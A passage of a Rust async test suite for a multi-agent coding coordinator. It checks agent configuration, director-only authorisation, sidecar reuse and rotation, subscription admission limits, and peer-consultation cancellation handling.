                let event = output.recv().await.expect("root actor ended");
                if let SessionEventKind::Error { message } = &event.kind {
                    panic!("root self-config error: {message}");
                }
                completed |= matches!(event.kind, SessionEventKind::TurnCompleted { .. });
                if completed
                    && matches!(
                        event.kind,
                        SessionEventKind::StatusChanged {
                            status: SessionStatus::Ready,
                            ..
                        }
                    )
                {
                    break;
                }
            }
        })
        .await
        .unwrap();
    }
    ready(&mut output).await;
    let initial = store.state(root).await.unwrap();
    assert!(initial.configuration.as_ref().unwrap().fast);
    assert_eq!(
        initial.configuration.as_ref().unwrap().effort.as_deref(),
        Some("medium")
    );
    for target in [
        "/root".to_string(),
        format!("session:{root}"),
        root.to_string(),
    ] {
        let value = coordinator
            .call_tool(
                "configure_agent",
                json!({"target":target,"fast":false,"effort":"high"}),
            )
            .await
            .unwrap();
        assert_eq!(value["agent"]["fast"], false);
        assert_eq!(value["agent"]["effort"], "high");
    }
    let before = store.state(root).await.unwrap().configuration;
    assert!(
        coordinator
            .call_tool(
                "configure_agent",
                json!({"target":format!("session:{}",Uuid::new_v4()),"fast":true})
            )
            .await
            .is_err()
    );
    assert!(
        coordinator
            .call_tool(
                "configure_agent",
                json!({"target":"self","fast":true,"ultrafast":true})
            )
            .await
            .is_err()
    );
    assert_eq!(store.state(root).await.unwrap().configuration, before);
    commands
        .send(HostCommand::Prompt {
            session_id: root,
            message_id: Uuid::new_v4(),
            text: "check roundtrip".into(),
            attachments: vec![],
            output_schema: None,
            delivery: PromptDelivery::Queue,
        })
        .await
        .unwrap();
    ready(&mut output).await;
    commands
        .send(HostCommand::Stop { session_id: root })
        .await
        .unwrap();
    tokio::time::timeout(Duration::from_secs(5), actor)
        .await
        .unwrap()
        .unwrap()
        .unwrap();
    drop(server);
    scratch.discard().await;
}

#[tokio::test]
async fn director_configures_live_child_speed_and_reuses_its_new_lane_after_wake() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let mut root_launch = launch();
    root_launch.cwd = directory.path().to_path_buf();
    root_launch
        .capabilities
        .provider_capabilities
        .push(crate::ProviderCapability {
            provider: CodingProvider::OpenCode,
            installed: true,
            version: None,
            authenticated: true,
            auth_detail: None,
            auth_methods: vec![crate::ProviderAuthMethod::Subscription],
            can_spawn: true,
            usage: None,
            billing: None,
            accounts: Vec::new(),
            account_strategy: None,
        });
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        2,
        Arc::new(FastPeerExecutor(RecordingPeerExecutor::default())),
        store.clone(),
    )
    .unwrap();
    let child = coordinator
        .spawn(SpawnSubagent {
            desktop: false,
            task_name: "worker".into(),
            message: "Remember this original prompt.".into(),
            provider: Some(CodingProvider::Claude),
            model: Some("claude-opus-5-5".into()),
            effort: Some("high".into()),
            fast: None,
            ultrafast: None,
        })
        .await
        .unwrap();
    let target = child.task_name.as_str();
    // The release gate runs this suite sequentially against one Postgres; a
    // child's journal delivery can take longer than five seconds late in that
    // run. Sleep between polls so this wait does not add scheduler pressure.
    tokio::time::timeout(Duration::from_secs(30), async {
        while coordinator.get(child.session_id).await.unwrap().status != SubagentStatus::Ready {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("child did not become Ready");

    let unauthorized = coordinator
        .call_tool_as(
            child.session_id,
            "configure_agent",
            json!({ "target": "/root", "provider": "codex" }),
        )
        .await
        .unwrap_err();
    assert!(unauthorized.to_string().contains("only the director"));
    assert!(
        coordinator
            .configure_child("/root", Some(CodingProvider::Codex), None, None, None, None)
            .await
            .unwrap_err()
            .to_string()
            .contains("not a child agent")
    );
    assert!(
        coordinator
            .configure_child(target, None, None, Some("invalid".into()), None, None)
            .await
            .is_err()
    );

    let configured = coordinator
        .call_tool_as(
            root,
            "configure_agent",
            json!({ "target": target, "provider": "codex", "model": "gpt-6-sol", "effort": "max", "fast": true }),
        )
        .await
        .unwrap();
    assert_eq!(
        configured["agent"]["session_id"],
        child.session_id.to_string()
    );
    assert_eq!(configured["agent"]["provider"], "codex");
    assert_eq!(configured["agent"]["model"], "gpt-6-sol");
    assert_eq!(configured["agent"]["effort"], "max");
    assert_eq!(configured["agent"]["fast"], true);
    assert_eq!(configured["agent"]["ultrafast"], false);
    let state = store.state(child.session_id).await.unwrap();
    let config = state.configuration.unwrap();
    assert_eq!(config.provider, CodingProvider::Codex);
    assert_eq!(config.model.as_deref(), Some("gpt-6-sol"));
    assert_eq!(config.effort.as_deref(), Some("max"));
    assert!(config.fast);
    assert!(!config.ultrafast);
    assert_eq!(
        state.latest_prompt.as_deref(),
        Some("Remember this original prompt.")
    );

    assert!(config.fast);
    assert!(coordinator.get(child.session_id).await.unwrap().fast);
    // An unsupported combined change must reject promptly and atomically.
    let before = store.state(child.session_id).await.unwrap().configuration;
    let rejected = tokio::time::timeout(
        Duration::from_secs(5),
        coordinator.call_tool(
            "configure_agent",
            json!({"target": target, "model": "gpt-6-luna", "effort": "xhigh", "fast": true}),
        ),
    )
    .await
    .unwrap()
    .unwrap_err();
    assert!(rejected.to_string().contains("does not offer fast"));
    assert_eq!(
        store.state(child.session_id).await.unwrap().configuration,
        before
    );
    let retained = coordinator
        .call_tool(
            "configure_agent",
            json!({"target": target, "effort": "xhigh"}),
        )
        .await
        .unwrap();
    assert_eq!(retained["agent"]["fast"], true);
    let disabled = coordinator
        .call_tool("configure_agent", json!({"target": target, "fast": false}))
        .await
        .unwrap();
    assert_eq!(disabled["agent"]["fast"], false);
    coordinator
        .call_tool("configure_agent", json!({"target": target, "fast": true}))
        .await
        .unwrap();

    coordinator.stop(target).await.unwrap();
    tokio::time::timeout(Duration::from_secs(30), async {
        while coordinator.get(child.session_id).await.unwrap().status != SubagentStatus::Stopped {
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("child did not become Stopped");
    coordinator.stop_and_wait(child.session_id).await.unwrap();
    let before_dormant_config = coordinator.get(child.session_id).await.unwrap();
    let mut config_activity = coordinator.subscribe();
    let dormant = coordinator
        .call_tool(
            "configure_agent",
            json!({
                "target": target, "provider": "codex", "model": "gpt-6-sol",
                "effort": "high", "fast": true
            }),
        )
        .await
        .unwrap();
    assert_eq!(dormant["agent"]["model"], "gpt-6-sol");
    assert_eq!(dormant["agent"]["effort"], "high");
    assert_eq!(dormant["agent"]["status"], "stopped");
    let saved = store
        .state(child.session_id)
        .await
        .unwrap()
        .configuration
        .unwrap();
    assert_eq!(saved.model.as_deref(), Some("gpt-6-sol"));
    assert_eq!(saved.effort.as_deref(), Some("high"));
    let published = match config_activity.try_recv().unwrap() {
        SubagentActivity::Stopped { agent } => agent,
        other => panic!("configuration must publish a stopped snapshot: {other:?}"),
    };
    assert!(published.supersedes(&before_dormant_config));
    let restarted = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        coordinator.root_launch.clone(),
        2,
        Arc::new(FastPeerExecutor(RecordingPeerExecutor::default())),
        store.clone(),
    )
    .unwrap();
    let updates = restarted
        .restore_from_events(&[SessionEvent::new(
            root,
            1,
            SessionEventKind::SubagentActivity {
                activity: SubagentActivityKind::Stopped,
                agent: before_dormant_config.clone(),
                event: None,
            },
        )])
        .await
        .unwrap();
    let restored = restarted.get(child.session_id).await.unwrap();
    assert_eq!(restored.status, SubagentStatus::Stopped);
    assert_eq!(restored.effort.as_deref(), Some("high"));
    assert!(restored.supersedes(&before_dormant_config));
    assert!(
        matches!(updates.as_slice(), [SubagentActivity::Stopped { .. }]),
        "same-status configuration recovery must be published"
    );
    // Restore the original fixture route, still without resuming the actor.
    coordinator
        .call_tool(
            "configure_agent",
            json!({
                "target": target, "model": "gpt-6-sol", "effort": "xhigh", "fast": true
            }),
        )
        .await
        .unwrap();
    assert_eq!(
        coordinator.get(child.session_id).await.unwrap().status,
        SubagentStatus::Stopped
    );
    coordinator
        .ensure_child_actor(child.session_id)
        .await
        .unwrap();
    let revived = coordinator.get(child.session_id).await.unwrap();
    assert_eq!(revived.session_id, child.session_id);
    assert_eq!(revived.provider, CodingProvider::Codex);
    assert_eq!(revived.model.as_deref(), Some("gpt-6-sol"));
    assert_eq!(revived.effort.as_deref(), Some("xhigh"));
    assert!(revived.fast);
    assert!(!revived.ultrafast);
    let standard = coordinator
        .call_tool("configure_agent", json!({"target": target, "fast": false}))
        .await
        .unwrap();
    assert_eq!(standard["agent"]["fast"], false);
    let premium = coordinator
        .call_tool(
            "configure_agent",
            json!({"target": target, "ultrafast": true}),
        )
        .await
        .unwrap();
    assert_eq!(premium["agent"]["fast"], false);
    assert_eq!(premium["agent"]["ultrafast"], true);
    let refused = coordinator
        .call_tool(
            "configure_agent",
            json!({"target": target, "fast": true, "ultrafast": true}),
        )
        .await
        .unwrap_err();
    assert!(refused.to_string().contains("choose either"));
    let unsupported = coordinator
        .call_tool("configure_agent", json!({"target": target, "provider": "open_code", "model": "opencode-go/deepseek-v4.1-flash", "fast": true}))
        .await
        .unwrap_err();
    assert!(
        unsupported.to_string().contains("does not offer fast mode"),
        "{unsupported:#}"
    );
    assert!(!coordinator.get(child.session_id).await.unwrap().fast);
    let own = coordinator
        .call_tool_as(
            child.session_id,
            "configure_agent",
            json!({"target":"self","effort":"medium"}),
        )
        .await
        .unwrap();
    assert_eq!(own["agent"]["session_id"], child.session_id.to_string());
    assert_eq!(own["agent"]["effort"], "medium");
    assert_eq!(
        coordinator
            .get(child.session_id)
            .await
            .unwrap()
            .effort
            .as_deref(),
        Some("medium")
    );

    coordinator.stop_all().await;
    scratch.discard().await;
}

#[tokio::test]
async fn ensuring_a_sidecar_reuses_one_idle_provider_session() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let mut root_launch = launch();
    root_launch.capabilities.multiplayer = false;
    root_launch.cwd = directory.path().to_path_buf();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store,
    )
    .unwrap();

    let first = coordinator
        .ensure_sidecar(
            "claude",
            CodingProvider::Claude,
            Some("claude-opus-5-5".to_string()),
            Some("high".to_string()),
        )
        .await
        .unwrap();
    let second = coordinator
        .ensure_sidecar(
            "claude",
            CodingProvider::Claude,
            Some("claude-opus-5-5".to_string()),
            Some("high".to_string()),
        )
        .await
        .unwrap();

    assert_eq!(first.session_id, second.session_id);
    assert_eq!(second.task_name, "/root/claude");
    assert_eq!(second.provider, CodingProvider::Claude);
    assert_eq!(second.model.as_deref(), Some("claude-opus-5-5"));
    assert_eq!(second.effort.as_deref(), Some("high"));

    coordinator.stop("/root/claude").await.unwrap();
    let resumed = coordinator
        .ensure_sidecar(
            "claude",
            CodingProvider::Claude,
            Some("claude-opus-5-5".to_string()),
            Some("high".to_string()),
        )
        .await
        .unwrap();
    assert_eq!(resumed.session_id, first.session_id);
    coordinator.stop("/root/claude").await.unwrap();
    scratch.discard().await;
}

#[tokio::test]
async fn rotating_a_sidecar_archives_the_old_identity_and_rebinds_the_lane() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let mut root_launch = launch();
    root_launch.capabilities.multiplayer = false;
    root_launch.cwd = directory.path().to_path_buf();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store,
    )
    .unwrap();

    let first = coordinator
        .ensure_sidecar(
            "gpt",
            CodingProvider::Codex,
            Some("gpt-6-sol".to_string()),
            Some("xhigh".to_string()),
        )
        .await
        .unwrap();
    let rotation = coordinator
        .rotate_sidecar(
            "gpt",
            CodingProvider::Codex,
            Some("gpt-6-luna".to_string()),
            Some("max".to_string()),
        )
        .await
        .unwrap();

    let archived = coordinator
        .list(None)
        .await
        .into_iter()
        .find(|agent| agent.session_id == first.session_id)
        .expect("archived sidecar remains visible");
    assert_ne!(rotation.session_id, first.session_id);
    assert_eq!(rotation.task_name, "/root/gpt");
    assert_eq!(rotation.model.as_deref(), Some("gpt-6-luna"));
    assert_eq!(rotation.effort.as_deref(), Some("max"));
    assert_eq!(archived.session_id, first.session_id);
    assert!(archived.task_name.starts_with("/root/peer_archive_"));
    assert_eq!(archived.status, SubagentStatus::Stopped);
    assert_eq!(
        coordinator
            .resolve_snapshot(&archived.task_name)
            .await
            .unwrap()
            .session_id,
        first.session_id
    );
    assert_eq!(coordinator.list(None).await.len(), 2);

    coordinator.stop("/root/gpt").await.unwrap();
    scratch.discard().await;
}

#[tokio::test]
async fn subagent_admission_rejects_a_provider_without_host_authentication() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let mut root_launch = launch();
    let claude = root_launch
        .capabilities
        .provider_capabilities
        .iter_mut()
        .find(|capability| capability.provider == CodingProvider::Claude)
        .unwrap();
    claude.authenticated = false;
    claude.auth_methods.clear();
    claude.can_spawn = false;
    claude.auth_detail = Some("Claude subscription is not authenticated".to_string());
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        2,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store,
    )
    .unwrap();

    let error = coordinator
        .ensure_sidecar(
            "claude",
            CodingProvider::Claude,
            Some("claude-opus-5-5".to_string()),
            Some("high".to_string()),
        )
        .await
        .unwrap_err()
        .to_string();
    assert!(error.contains("Claude cannot spawn"));
    assert!(error.contains("not authenticated"));
    scratch.discard().await;
}

#[tokio::test]
async fn subagent_admission_rejects_an_exhausted_subscription() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let mut root_launch = launch();
    let claude = root_launch
        .capabilities
        .provider_capabilities
        .iter_mut()
        .find(|capability| capability.provider == CodingProvider::Claude)
        .unwrap();
    claude.can_spawn = false;
    claude.usage = Some(crate::ProviderUsage {
        availability: crate::ProviderUsageAvailability::Exhausted,
        windows: vec![crate::ProviderUsageWindow {
            label: "5-hour".to_string(),
            used_percent: 100,
            resets_at: None,
            global: true,
        }],
        detail: Some("Claude subscription usage is exhausted".to_string()),
        plan: None,
        banked_reset_count: 0,
        banked_resets: Vec::new(),
    });
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        2,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store,
    )
    .unwrap();

    let error = coordinator
        .ensure_sidecar(
            "claude",
            CodingProvider::Claude,
            Some("claude-opus-5-5".to_string()),
            Some("high".to_string()),
        )
        .await
        .unwrap_err()
        .to_string();
    assert!(error.contains("Claude cannot spawn"));
    assert!(error.contains("usage is exhausted"));
    scratch.discard().await;
}

#[tokio::test]
async fn free_opencode_go_model_spawns_when_subscription_quota_is_exhausted() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let mut root_launch = launch();
    root_launch.cwd = directory.path().to_path_buf();
    root_launch
        .capabilities
        .provider_capabilities
        .push(crate::ProviderCapability {
            provider: CodingProvider::OpenCode,
            installed: true,
            version: Some("test".to_string()),
            authenticated: true,
            auth_detail: Some("test OpenCode Go credentials".to_string()),
            auth_methods: vec![crate::ProviderAuthMethod::Subscription],
            can_spawn: true,
            usage: Some(crate::ProviderUsage {
                availability: crate::ProviderUsageAvailability::Exhausted,
                windows: vec![crate::ProviderUsageWindow {
                    label: "Weekly".to_string(),
                    used_percent: 100,
                    resets_at: None,
                    global: true,
                }],
                detail: Some("OpenCode Go subscription usage is exhausted".to_string()),
                plan: None,
                banked_reset_count: 0,
                banked_resets: Vec::new(),
            }),
            billing: Some(crate::BillingLane::Subscription),
            accounts: Vec::new(),
            account_strategy: None,
        });
    let mut unauthenticated = root_launch.clone();
    let capability = unauthenticated
        .capabilities
        .provider_capabilities
        .iter_mut()
        .find(|capability| capability.provider == CodingProvider::OpenCode)
        .unwrap();
    capability.authenticated = false;
    capability.auth_methods.clear();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        2,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store,
    )
    .unwrap();

    let free = coordinator
        .subagent_launch(
            root,
            &SpawnSubagent {
                desktop: false,
                task_name: "free_go_worker".into(),
                message: "Complete this bounded task.".into(),
                provider: Some(CodingProvider::OpenCode),
                model: Some("opencode-go/hungerg-free".into()),
                effort: None,
                fast: None,
                ultrafast: None,
            },
        )
        .await
        .unwrap();
    assert_eq!(free.provider, CodingProvider::OpenCode);
    assert_eq!(free.model.as_deref(), Some("opencode-go/hungerg-free"));

    let paid_error = coordinator
        .subagent_launch(
            root,
            &SpawnSubagent {
                desktop: false,
                task_name: "paid_go_worker".into(),
                message: "Complete this bounded task.".into(),
                provider: Some(CodingProvider::OpenCode),
                model: Some("opencode-go/deepseek-v4.1-flash".into()),
                effort: None,
                fast: None,
                ultrafast: None,
            },
        )
        .await
        .unwrap_err()
        .to_string();
    assert!(paid_error.contains("usage is exhausted"), "{paid_error}");

    let auth_error = ensure_provider_can_spawn(
        &unauthenticated,
        CodingProvider::OpenCode,
        Some("opencode-go/hungerg-free"),
    )
    .await
    .unwrap_err()
    .to_string();
    assert!(auth_error.contains("cannot spawn"), "{auth_error}");
    scratch.discard().await;
}

#[tokio::test]
async fn persistent_peer_consultation_reuses_the_sidecar_and_returns_to_the_primary() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let prompts = Arc::new(StdMutex::new(Vec::new()));
    let executor = RecordingPeerExecutor {
        prompts: Arc::clone(&prompts),
    };
    let mut root_launch = launch();
    root_launch.capabilities.multiplayer = false;
    root_launch.cwd = directory.path().to_path_buf();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        3,
        Arc::new(executor),
        store,
    )
    .unwrap();

    let first = coordinator
        .consult_peer(CodingProvider::Codex, None, "Compare the API boundaries.")
        .await
        .unwrap();
    let first_thread = first["thread"].as_str().unwrap().to_string();
    let second = coordinator
        .consult_peer(
            CodingProvider::Codex,
            None,
            "Now revisit the cancellation edge case.",
        )
        .await
        .unwrap();
    let reverse = coordinator
        .consult_peer(
            CodingProvider::Claude,
            None,
            "As the Claude primary, ask GPT to challenge the conclusion.",
        )
        .await
        .unwrap();

    assert_eq!(first["persistent"], true);
    assert_eq!(first["provider"], "claude");
    assert_eq!(first["response"], "persistent peer reply 1");
    assert_eq!(second["response"], "persistent peer reply 2");
    assert_eq!(second["thread"], first_thread);
    assert_eq!(reverse["provider"], "codex");
    assert_eq!(reverse["thread"], "/root/gpt");
    assert_eq!(reverse["response"], "persistent peer reply 3");
    let prompts = prompts.lock().unwrap().clone();
    assert_eq!(prompts.len(), 3);
    assert!(prompts[0].contains("Compare the API boundaries."));
    assert!(prompts[1].contains("cancellation edge case"));
    assert!(prompts[0].contains("persistent private Claude peer"));
    assert!(prompts[2].contains("As the Claude primary"));
    coordinator.stop("/root/claude").await.unwrap();
    coordinator.stop("/root/gpt").await.unwrap();
    scratch.discard().await;
}

#[tokio::test]
async fn canceled_peer_consultation_is_queued_privately_and_cannot_satisfy_the_next_call() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let calls = Arc::new(AtomicUsize::new(0));
    let first_started = Arc::new(tokio::sync::Notify::new());
    let release_first = Arc::new(tokio::sync::Notify::new());
    let executor = ControlledPeerExecutor {
        calls: Arc::clone(&calls),
        first_started: Arc::clone(&first_started),
        release_first: Arc::clone(&release_first),
    };
    let mut root_launch = launch();
    root_launch.capabilities.multiplayer = false;
    root_launch.cwd = directory.path().to_path_buf();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        2,
        Arc::new(executor),
        store.clone(),
    )
    .unwrap();

    let started = first_started.notified();
    tokio::pin!(started);
    let first = tokio::spawn({
        let coordinator = coordinator.clone();
        async move {
            coordinator
                .consult_peer(CodingProvider::Codex, None, "first consultation")
                .await
        }
    });
    tokio::time::timeout(Duration::from_secs(5), started)
        .await
        .expect("fake peer executor starts");
    let sidecar = coordinator.resolve_snapshot("/root/claude").await.unwrap();
    first.abort();
    assert!(first.await.unwrap_err().is_cancelled());

    let second = tokio::spawn({
        let coordinator = coordinator.clone();
        async move {
            coordinator
                .consult_peer(CodingProvider::Codex, None, "second consultation")
                .await
        }
    });
    let mut queued_second = false;
    for _ in 0..200 {
        queued_second = store
            .read(sidecar.session_id)
            .await
            .unwrap()
            .iter()
            .any(|event| {
                matches!(
                    &event.kind,
                    SessionEventKind::Message {
                        actor: EventActor::User,
                        text,
                        status: MessageStatus::Queued,
                        ..
                    } if text.contains("second consultation")
                )
            });
        if queued_second {
            break;
        }
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    assert!(
        queued_second,
        "the second consultation was not safely queued"
    );

    release_first.notify_one();
    let second = tokio::time::timeout(Duration::from_secs(3), second)
        .await
        .expect("second consultation should finish")
        .unwrap()
        .unwrap();
    assert_eq!(second["response"], "peer final 2");
    assert_eq!(calls.load(Ordering::SeqCst), 2);

    let mut abandoned_result = None;
    for _ in 0..200 {
        abandoned_result = coordinator
            .take_root_inbox()
            .await
            .into_iter()
            .find(|message| message.text.contains("peer final 1"));
        if abandoned_result.is_some() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(5)).await;
    }
    let abandoned_result = abandoned_result.expect("abandoned result should reach the director");
    assert_eq!(abandoned_result.delivery, PromptDelivery::Queue);
    assert!(abandoned_result.text.contains("original tool call ended"));
    coordinator.stop("/root/claude").await.unwrap();
    scratch.discard().await;
}

#[tokio::test]
async fn persistent_peer_empty_turn_fails_at_its_correlated_completion_boundary() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let mut root_launch = launch();
    root_launch.capabilities.multiplayer = false;
    root_launch.cwd = directory.path().to_path_buf();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        2,
        Arc::new(EmptyPeerExecutor),
        store,
    )
    .unwrap();

    let error = tokio::time::timeout(
        Duration::from_secs(2),
        coordinator.consult_peer(CodingProvider::Codex, None, "return no answer"),
    )
    .await
    .expect("empty peer turn should fail immediately")
    .unwrap_err()
    .to_string();
    assert!(error.contains("empty response"));
    coordinator.stop("/root/claude").await.unwrap();
    scratch.discard().await;
}

#[test]
fn cross_provider_peer_does_not_inherit_an_incompatible_model_or_effort() {
    assert_eq!(
        default_model_for_cross_provider_peer(CodingProvider::Claude).as_deref(),
        Some(borg_provider::claude_product_model())
    );
    assert_eq!(
        default_effort_for_cross_provider_peer(CodingProvider::Claude).as_deref(),
        Some(borg_provider::claude_default_effort())
    );
    assert_eq!(
        default_model_for_cross_provider_peer(CodingProvider::Codex).as_deref(),
        Some(borg_provider::codex_product_model())
    );
    assert_eq!(
        default_model_for_cross_provider_peer(CodingProvider::OpenRouter).as_deref(),
        Some(borg_provider::openrouter_product_model())
    );
    assert_eq!(
        default_effort_for_cross_provider_peer(CodingProvider::OpenRouter),
        None
    );
}

#[test]
fn persistent_peer_defaults_to_the_opposite_provider_and_stable_sidecar_profile() {
    let (provider, model, effort) =
        resolve_persistent_peer_profile(CodingProvider::Codex, None).unwrap();
    assert_eq!(provider, CodingProvider::Claude);
    assert_eq!(
        model.as_deref(),
        Some(borg_provider::claude_product_model())
    );
    assert_eq!(effort.as_deref(), Some("high"));

    let (provider, model, effort) =
        resolve_persistent_peer_profile(CodingProvider::Claude, None).unwrap();
    assert_eq!(provider, CodingProvider::Codex);
    assert_eq!(model.as_deref(), Some(borg_provider::codex_product_model()));
    assert_eq!(
        effort.as_deref(),
        Some(borg_provider::codex_default_effort())
    );

    let (provider, model, effort) =
        resolve_persistent_peer_profile(CodingProvider::Codex, Some("claude-fable-5-2@high"))
            .unwrap();
    assert_eq!(provider, CodingProvider::Claude);
    assert_eq!(model.as_deref(), Some("claude-fable-5-2"));
    assert_eq!(effort.as_deref(), Some("high"));

    let (provider, model, effort) =
        resolve_persistent_peer_profile(CodingProvider::Codex, Some("claude-sonnet-5-5@low"))
            .unwrap();
    assert_eq!(provider, CodingProvider::Claude);
    assert_eq!(model.as_deref(), Some("claude-sonnet-5-5"));
    assert_eq!(effort.as_deref(), Some("low"));
}

#[test]
fn live_child_limit_and_task_names_are_enforced() {
    let mut table = SubagentTable {
        root_session_id: Uuid::new_v4(),
        max_children: 1,
        entries: HashMap::new(),
        task_names: HashMap::new(),
        parking: None,
        resume_after_restore: Vec::new(),
    };
    let child = table.reserve("first", &launch()).unwrap();
    assert!(table.reserve("second", &launch()).is_err());
    table
        .entries
        .get_mut(&child.session_id)
        .unwrap()
        .snapshot
        .status = SubagentStatus::Stopped;
    table
        .entries
        .get_mut(&child.session_id)
        .unwrap()
        .snapshot
        .lifecycle = Some(SubagentLifecycle::Stopped);
    assert!(table.reserve("second", &launch()).is_ok());
    assert!(table.reserve("SECOND", &launch()).is_err());
}

#[test]
fn ready_children_do_not_consume_live_child_limit() {
    let mut table = SubagentTable {
        root_session_id: Uuid::new_v4(),
        max_children: 1,
        entries: HashMap::new(),
        task_names: HashMap::new(),
        parking: None,
        resume_after_restore: Vec::new(),
    };
    let child = table.reserve("completed", &launch()).unwrap();
    table
        .entries
        .get_mut(&child.session_id)
        .unwrap()
        .snapshot
        .status = SubagentStatus::Ready;
    table
        .entries
        .get_mut(&child.session_id)
        .unwrap()
        .snapshot
        .lifecycle = Some(SubagentLifecycle::Ready);

    assert!(table.reserve("new_work", &launch()).is_ok());
}

#[tokio::test]
async fn an_idle_child_releases_retained_context_and_a_stop_still_stops() {
    let table = Arc::new(Mutex::new(SubagentTable {
        root_session_id: Uuid::new_v4(),
        max_children: 4,
        entries: HashMap::new(),
        task_names: HashMap::new(),
        parking: None,
        resume_after_restore: Vec::new(),
    }));
    let activity_at = Utc::now() - chrono::Duration::days(1);
    let (child_id, mut released_rx) = {
        let mut table = table.lock().await;
        let child = table.reserve("worker", &launch()).unwrap();
        let (commands, released_rx) = mpsc::channel(4);
        let entry = table.entries.get_mut(&child.session_id).unwrap();
        entry.snapshot.updated_at = activity_at - chrono::Duration::minutes(1);
        entry.snapshot.status = SubagentStatus::Running;
        entry.snapshot.lifecycle = Some(SubagentLifecycle::Running);
        entry.commands = Some(commands);
        (child.session_id, released_rx)
    };

    let mut idle = SessionEvent::new(
        child_id,
        1,
        SessionEventKind::StatusChanged {
            status: SessionStatus::Ready,
            lifecycle: None,
            detail: None,
        },
    );
    idle.created_at = activity_at;
    update_from_session_event(&table, child_id, &idle).await;

    {
        let table = table.lock().await;
        let entry = table.entries.get(&child_id).unwrap();
        assert_eq!(entry.snapshot.status, SubagentStatus::Ready);
        assert_eq!(
            entry.snapshot.updated_at, activity_at,
            "replay must preserve activity time"
        );
        assert!(
            entry.commands.is_some(),
            "an idle child must stay addressable and wakeable"
        );
        assert!(!entry.dormant);
    }
    assert!(matches!(
        released_rx.try_recv(),
        Ok(HostCommand::ReleaseRetainedContext { session_id }) if session_id == child_id
    ));

    update_from_session_event(
        &table,
        child_id,
        &SessionEvent::new(
            child_id,
            2,
            SessionEventKind::StatusChanged {
                status: SessionStatus::Stopped,
                lifecycle: None,
                detail: None,
            },
        ),
    )
    .await;
    assert!(matches!(
        finish_agent(&table, child_id, None).await,
        Some(SubagentActivity::Stopped { .. })
    ));
    assert_eq!(
        table.lock().await.entries[&child_id].snapshot.status,
        SubagentStatus::Stopped
    );
}

#[tokio::test]
async fn bookkeeping_events_do_not_move_a_childs_last_activity() {
    // The roster lists idle agents by `updated_at`; a usage or context refresh
    // arriving after the work finished must not reorder them.
    let table = Arc::new(Mutex::new(SubagentTable {
        root_session_id: Uuid::new_v4(),
        max_children: 4,
        entries: HashMap::new(),
        task_names: HashMap::new(),
        parking: None,
        resume_after_restore: Vec::new(),
    }));
    let finished_at = Utc::now() - chrono::Duration::hours(3);
    let child_id = {
        let mut table = table.lock().await;
        let child = table.reserve("worker", &launch()).unwrap();
        let entry = table.entries.get_mut(&child.session_id).unwrap();
        entry.snapshot.updated_at = finished_at;
        child.session_id
    };

    update_from_session_event(
        &table,
        child_id,
        &SessionEvent::new(
            child_id,
            1,
            SessionEventKind::ContextWindowUpdated {
                context_tokens: 10,
                context_window_tokens: 100,
            },
        ),
    )
    .await;
    assert_eq!(
        table.lock().await.entries[&child_id].snapshot.updated_at,
        finished_at
    );

    update_from_session_event(
        &table,
        child_id,
        &SessionEvent::new(
            child_id,
            2,
            SessionEventKind::StatusChanged {
                status: SessionStatus::Running,
                lifecycle: None,
                detail: None,
            },
        ),
    )
    .await;
    assert!(table.lock().await.entries[&child_id].snapshot.updated_at > finished_at);
}

#[tokio::test]
async fn a_store_pool_timeout_parks_a_child_but_other_errors_still_fail_it() {
    let table = Arc::new(Mutex::new(SubagentTable {
        root_session_id: Uuid::new_v4(),
        max_children: 4,
